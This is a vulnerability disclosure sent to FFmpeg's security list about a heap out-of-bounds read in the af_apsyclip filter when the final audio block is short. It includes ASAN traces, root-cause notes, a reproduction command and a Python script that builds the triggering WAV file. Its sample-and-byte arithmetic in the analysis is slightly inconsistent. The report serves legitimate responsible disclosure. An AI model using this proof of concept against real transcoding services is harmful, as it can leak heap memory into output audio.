# FFmpeg af_apsyclip EOF short-block heap-buffer-overflow read

**Date:** 2026-11-17
**Target:** FFmpeg `libavfilter/af_apsyclip.c`, upstream `FFmpeg/FFmpeg` master
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Reported privately; upstream status not confirmed.

---

Subject: [security] libavfilter/af_apsyclip: heap-buffer-overflow (OOB read) on the final short block of an audio stream

To: ffmpeg-security@ffmpeg.org
Attachment: apsyclip_eof_oob_read_poc.wav (176,444 bytes)

---

## 1. Human reviewer

Xinyu.Su (xinyu.su@zut.edu.cn)

## 2. Human contributor who found the issue

Xinyu.Su, Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)

Found during the same manually-triaged libavfilter audio filter audit that reported
the af_adrc issue; identified by reviewing every fixed-block consumer
(`ff_inlink_consume_samples(..., N, N, ...)`) for unguarded copies, then verified
end-to-end with an unmodified ffmpeg binary.

## 3. Reproducible testcase

```
ffmpeg -i apsyclip_eof_oob_read_poc.wav -af apsyclip -f wav out.wav
```

Default filter options. Input: 1-second 44.1 kHz stereo PCM s16 WAV.
44100 % 64 = 4, so the final block delivered by the EOF path has 4 samples,
smaller than the filter's overlap of 64 (overlap = fft_size/4 = 64 at sample
rates <= 50 kHz; 128 for > 50 kHz; 256 for > 100 kHz).

ASAN output (unmodified binary, ASAN build):

```
==2846235==ERROR: AddressSanitizer: heap-buffer-overflow
READ of size 4 at 0x511000083ee0 thread T5
    #0 (in psy_channel, unsymbolized CLI build)
0x511000083ee0 is located 0 bytes after 160-byte region [0x511000083e40,0x511000083ee0)
allocated by thread T2 (af#0:0) ... frame pool allocation
```

Symbolized backtrace from the same code path (tools/target_avaudio_fuzzer, ASAN+libFuzzer
harness driving `buffer -> apsyclip -> abuffersink` with default options):

```
==2859561==ERROR: AddressSanitizer: heap-buffer-overflow
READ of size 4 at 0x511000000ae0 thread T0
    #0 psy_channel libavfilter/af_apsyclip.c:518:24
    #1 psy_channels libavfilter/af_apsyclip.c:539:9
    #2 default_execute libavfilter/avfilter.c:703:17
    #3 filter_frame libavfilter/af_apsyclip.c:560:5
    #4 activate libavfilter/af_apsyclip.c:588:16
    #5 ff_filter_activate libavfilter/avfilter.c:1468:26
    #6 get_frame_internal libavfilter/buffersink.c:122:19
```

The crash reproduces deterministically.

## 4. Source code identification

FFmpeg 8.0.git, commit 5d5a38a7 (2026-10-29 master snapshot).
ASAN build: clang, `--toolchain=clang-asan-ubsan-fuzz`, Linux x86-64.

## 5. Line-numbered backtrace

See section 3 (both builds). OOB read site: `psy_channel libavfilter/af_apsyclip.c:518`,
inside the loop
`for (int n = 0; n < s->overlap; n++) in_buffer[n] = src[n] * s->level_in;`
where `src` is `in->extended_data[ch]`.

## 6. Verified analysis (root cause)

- `activate()` (libavfilter/af_apsyclip.c:588) requests exactly `s->overlap` samples:
  `ff_inlink_consume_samples(inlink, s->overlap, s->overlap, &in)`.
- At end of stream, `ff_inlink_consume_samples()` lowers the minimum to the number
  of queued samples, so the final frame can have `in->nb_samples < s->overlap`
  (e.g. 4 samples = 160-byte plane at 2 channels... 40 samples at one channel).
- `psy_channel()` (libavfilter/af_apsyclip.c:517-518) loops over `s->overlap`
  samples of `in->extended_data[ch]` with no check against `in->nb_samples`,
  reading up to `(s->overlap - in->nb_samples) * 4` bytes past the end of the
  input frame plane.
- The out-of-bounds values are multiplied by `level_in` and stored into
  `in_buffer`, then processed through the STFT chain and influence the filter's
  output audio samples, so adjacent heap contents can be mixed into the output
  audio of the transcoding process.

Same EOF short-block defect class as the af_adrc issue reported separately and
af_anlmdn (issue #25752).

## 7. Introducing commit

Not determined. libavfilter/af_apsyclip.c has had no commits in the last 20 months
other than an unrelated refactor.

## 8. Script that generated the input file

```python
import struct, random
sr = 44100            # 44100 % 64 = 4 -> final EOF block has 4 samples
n  = sr * 1           # 1 second, stereo, s16
random.seed(11)
data = bytes(random.getrandbits(8) for _ in range(n * 4))
hdr  = (b"RIFF" + struct.pack("<I", 36 + len(data)) + b"WAVEfmt "
        + struct.pack("<IHHIIHH", 16, 1, 2, sr, sr * 4, 4, 16)
        + b"data" + struct.pack("<I", len(data)))
open("apsyclip_eof_oob_read_poc.wav", "wb").write(hdr + data)
```

## 9. Fix

Not included. (Per project policy.)

## 10. Related identifiers

None yet (no CVE, no prior ticket). Duplication check performed on 2026-11-17:
no issue on code.ffmpeg.org mentions af_apsyclip; no libavfilter commit since
2026-10-25 touches af_apsyclip.c; `git log` on libavfilter/af_apsyclip.c shows
only an unrelated refactor in the last 20 months.

Proposed classification: CWE-125 (Out-of-bounds Read).
Suggested CVSS v3.1 base score: 5.3 (Medium) —
AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N.